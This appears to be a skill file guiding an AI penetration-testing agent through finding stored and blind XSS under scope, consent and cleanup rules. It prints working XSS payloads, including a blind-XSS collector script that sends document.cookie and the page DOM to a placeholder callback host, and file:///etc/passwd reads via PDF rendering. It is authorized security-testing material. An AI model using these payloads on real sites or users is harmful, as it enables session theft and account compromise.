---
id: stored-xss
name: Stored XSS
description: "Stored/persistent XSS with storage→render mapping, victim-view execution proof, second-order paths, blind XSS callbacks, self-XSS escalation and CSP-on-render check."
aliases: [stored-xss, persistent-xss, sxss]
triggers: [stored xss, persistent xss, stored cross site scripting, second order xss, blind xss, admin panel xss]
route: xss
---

# Stored XSS

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Scope is STORED only. Reflected-only → reflected-xss. DOM-only without persistence → dom-xss. -->
<!-- Tool watchdog applies: any crawler / callback collector / fuzzer > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: execution in the VICTIM's actual UI (not only your own view). -->
<!-- No destructive payloads: no real cookie exfil against real users, no RCE chains. -->
<!-- OPSEC: use console.log during testing; alert only for the final PoC; document + clean up payloads. -->

## When to use

Input is **persisted** and later rendered to another user, role, or tenant.

Also use when:

- You can inject into a field another role will view (admin, support, reviewer).
- The payload fires in a context you cannot directly observe (blind XSS).
- Data is imported (CSV/JSON/XML) and later rendered in an admin panel.
- Filenames, metadata, or logs are stored and displayed elsewhere.

Out of scope (load the listed skill):

- Reflected-only (immediate response, no persistence) → `reflected-xss`
- DOM-only sinks without server persistence → `dom-xss`
- Deep CSP bypass (JSONP/Angular CDN) → `dom-xss` (browser context) or record a
  coverage gap
- Post-exploitation RCE (WordPress chain, plugin editor) → use the matching class
  skill

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- Two accounts you control (A the injector, B the victim-view) — ideally
  different roles.
- Baseline request/response for the storage endpoint (raw, timestamped).
- A browser you control (Chrome DevTools MCP or manual) for victim-view proof.
- For blind XSS: a user-provided Collaborator/Interactsh/XSS Hunter callback
  domain.
- Stop condition written: first proof of execution in victim's UI, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout,
   `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected
   cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason,
   evidence path.

Applies to crawlers, callback collectors, batch fuzzers.

## Phase 0 — Storage → render map

For each candidate input, record the four facts:

| Fact | Question |
| --- | --- |
| Storage point | Where is input saved? (comment, profile, ticket, filename, metadata, log) |
| Render point | Where is it displayed? (same page, other page, admin panel, email, PDF) |
| Render context | HTML body, attribute, JS block, JSON, email template, PDF |
| Who sees it | Self only (self-XSS), other users, admins, support |

Common storage → render pairs:

| Storage point | Render point | Impact |
| --- | --- | --- |
| Comment / post body | Public page | All visitors |
| Profile / display name | Profile page, admin user list | Other users, admins |
| Support ticket | Admin ticket viewer | Admin (blind) |
| File upload filename | File listing page | Other users |
| `Referer` / `User-Agent` | Analytics dashboard, admin logs | Admin (blind) |
| Form field (address, bio) | Invoice, PDF export, email | Varies |
| CSV / JSON / XML import | Admin data viewer | Admin (blind) |
| Webhook URL / config | Admin config page | Admin (blind) |

## Phase 1 — Canary and persistence proof

- [ ] Submit a benign canary (`sxss-<rand>` plus `<b>canary</b>`).
- [ ] Reload the storage page — persists?
- [ ] Open in a **fresh session** (account B) — persists?
- [ ] Log out, log in as B — persists?
- [ ] Check if admin/support views exist for the same data.
- [ ] Note the encoding applied at render (raw, HTML-encoded, JS-escaped,
      JSON-escaped).
- [ ] Note the `Content-Type` of the render route (only `text/html` is
      executable).
- [ ] Note CSP on the exact render route.

> Persistence without execution is **not** a finding. Move to Phase 2 only after
> you have proof the canary survives a session change.

## Phase 2 — Payloads

### Basic (try simple first)

Use `console.log` during testing; `alert` only for the final PoC.

```html
<script>console.log('XSS:'+document.domain)</script>
<img src=x onerror=console.log('XSS:'+document.domain)>
<svg onload=console.log('XSS:'+document.domain)>
```

### `<script>` stripped, event handlers work

```html
<img src=x onerror=alert(document.domain)>
<details open ontoggle=alert(document.domain)>
<video src=_ onloadstart=alert(document.domain)>
<body onload=alert(document.domain)>
```

### Tags stripped, attributes survive

```text
" autofocus onfocus=alert(document.domain) "
' onmouseover=alert(document.domain) '
```

### Rich text / WYSIWYG

```html
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
```

### File upload filenames

```text
"><img src=x onerror=alert(document.domain)>.png
<svg onload=alert(1)>.svg
```

### SVG file upload

```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle r="50"/>
</svg>
```

### Email / notification templates (HTML email)

```html
<img src="https://ATTACKER/pixel?c=" onerror="this.src+='err'">
```

### PDF generation (server-side)

If stored input renders into a PDF (wkhtmltopdf, Puppeteer):

```html
<script>document.write(location)</script>
<iframe src="file:///etc/passwd">
<script>x=new XMLHttpRequest();x.open('GET','file:///etc/passwd');x.send();x.onload=function(){document.write(x.responseText)}</script>
```

Only test PDF/file:// paths on content you own; no real file exfil.

## Phase 3 — Victim-view execution proof

- [ ] Log in as account B (victim-view).
- [ ] Navigate to the render route.
- [ ] Confirm execution: console log, DOM change, alert, network callback.
- [ ] Capture: console output, DOM state, screenshot (with address bar).
- [ ] Repeat from a clean session (no cache, no DevTools).
- [ ] If the payload only executes in A's own view → it is self-XSS (Phase 5).

### Second-order paths

- [ ] Import data (CSV/JSON/XML) → renders in admin data viewer.
- [ ] API to admin panel (submit via API, render in admin UI).
- [ ] Email preview (submit content that the app renders as an email).
- [ ] Ticket reply → renders in support dashboard.

## Phase 4 — Blind XSS

When you can inject but cannot see where it renders.

### Setup

- [ ] User-provided Collaborator/Interactsh/XSS Hunter domain recorded in
      `notes/session-bootstrap.md`.
- [ ] Self-hosted collector under your control (bounded).

### Payload (external script — more reliable than inline)

```html
"><script src="https://<collab>/bxss.js"></script>
```

Minimal collector (`bxss.js`):

```js
var d = document;
var msg = 'URL: '+d.URL+'\nCOOKIE: '+d.cookie+'\nDOM:\n'+d.documentElement.innerHTML;
fetch('https://<collab>/collect?'+encodeURIComponent(msg));
```

### Common blind injection points

- [ ] Contact forms (admin views submissions)
- [ ] Support tickets (support agents view in dashboard)
- [ ] User-Agent / Referer (logged in admin analytics)
- [ ] Registration fields (admin user management panel)
- [ ] Error messages (developer error log viewer)
- [ ] File upload metadata (EXIF, filenames in admin file manager)
- [ ] Webhook configuration (admin config page)

### Tips

- [ ] Keep inline payloads short (storage fields truncate).
- [ ] Test with a simple callback first, then deploy the heavy payload.
- [ ] Payloads may fire days/weeks later when an admin views the data.
- [ ] Record exact injection point + timestamp for cleanup.

## Phase 5 — Self-XSS escalation

If the payload only executes in the injector's own view, it may still be
exploitable.

- [ ] CSRF + Self-XSS: force the victim to submit the payload via CSRF.
- [ ] Login CSRF + Self-XSS: log victim into the attacker's account, trigger
      self-XSS.
- [ ] Clickjacking + Self-XSS: frame the page, trick the user into pasting the
      payload.
- [ ] Cookie tossing: from a subdomain, set a cookie that triggers XSS on the
      main domain.

Load `csrf` / `clickjacking` for the full chain playbooks.

## Phase 6 — CSP on the render route

Only check CSP on the exact route that renders the payload.

- [ ] `Content-Security-Policy` header present?
- [ ] `script-src` allows your payload's origin / `'unsafe-inline'` /
      `'unsafe-eval'`?
- [ ] `default-src` applies?
- [ ] `base-uri` restricted?
- [ ] CSP report-only (does not block)?

If CSP blocks the payload:

- [ ] Note the block, do not pivot to full CSP-bypass matrix here.
- [ ] Load `dom-xss` for JSONP, AngularJS CDN, base-uri and unsafe-eval
      exceptions.
- [ ] A stored XSS blocked by CSP is still a finding, but severity is lower.

## Phase 7 — Safe impact demonstration

Demonstrate impact on your own accounts, not on real users.

- [ ] Console log with `document.domain` (evidence of execution context).
- [ ] CSRF-via-XSS on your own account (e.g., change your own bio via the XSS).
- [ ] Admin action simulation on your own admin test account (if you have one).
- [ ] Do not steal real cookies, do not persist a keylogger, do not modify real
      users' data.

## Phase 8 — Cleanup (mandatory)

- [ ] Delete or edit every injected payload you created (comments, profile,
      ticket).
- [ ] Note the exact storage location + timestamp in
      `notes/session-bootstrap.md`.
- [ ] If a payload persists (immutable log), request the program owner to purge.
- [ ] Never leave a live payload in production.

## High-value signals

- Execution in an admin, support, or moderation context.
- Payload survives sanitization and executes without victim interaction.
- Stored data is rendered in multiple products or tenants.
- CSP absent or bypassable on the rendering route.
- Second-order path (import → admin viewer).
- Blind XSS callback with admin URL/DOM.
- Self-XSS escalates via CSRF/clickjacking/cookie tossing.

## Evidence

- Exact input, storage location, rendering route, UTC timestamp.
- Proof of persistence across sessions (screenshots from A and B).
- Victim-view screenshot + console + DOM.
- For blind: callback log (timestamp, URL, source IP, DOM excerpt — redacted).
- Response headers (CSP) on the exact render route.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Payload stored but HTML-encoded at render time.
- Only the submitter's own view executes it (self-XSS) and no escalation exists.
- CSP blocks execution and no bypass exists (record as lower-severity).
- Renderer strips the payload or serves it as an attachment
  (`Content-Disposition: attachment`).
- Payload is visible but never reaches an executable sink.
- Blind callback caused by the browser, not the admin's browser (check source
  IP/UA).
- Shared collaborator hit from an unrelated scan (no unique token correlation).
- Payload stored in one tenant and rendered in another — but only for your own
  test accounts (confirm cross-tenant impact before claiming).
- Admin may not have viewed the page yet (blind XSS can take time; do not claim
  until a callback lands).

## Learning engine hooks (optional, recommended)

`during_testing` signals: `stored_persists_across_sessions`,
`stored_executes_in_victim_view`, `stored_admin_context`,
`second_order_render`, `blind_xss_callback`, `self_xss_only`,
`self_xss_escalated`, `csp_blocks_stored_payload`,
`payload_persisted_across_tenants`.

`after_finding` severity calibrated by `prioritization.md`; non-confirmed capped
at P2.

## Promotion & FP gate

- Never promote past OBSERVATION without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first proof of execution in the victim's actual UI.
- No destructive payloads: no real cookie exfil, no keylogger on real users, no
  RCE chains.
- OPSEC: `console.log` during testing, `alert` only for the final PoC.
- Clean up injected payloads after testing; record exact storage location +
  timestamp.
- Blind XSS uses only the user-provided Collaborator/Interactsh/XSS Hunter.

## Reporting

State the storage location, the rendering context, the victim role that executes
it and the impact. Include persistence proof across sessions, victim-view
execution proof, response headers (CSP), and cleanup confirmation. Recommend
output encoding at render time, sanitization, and a strict CSP. Note self-XSS
escalation paths if applicable.
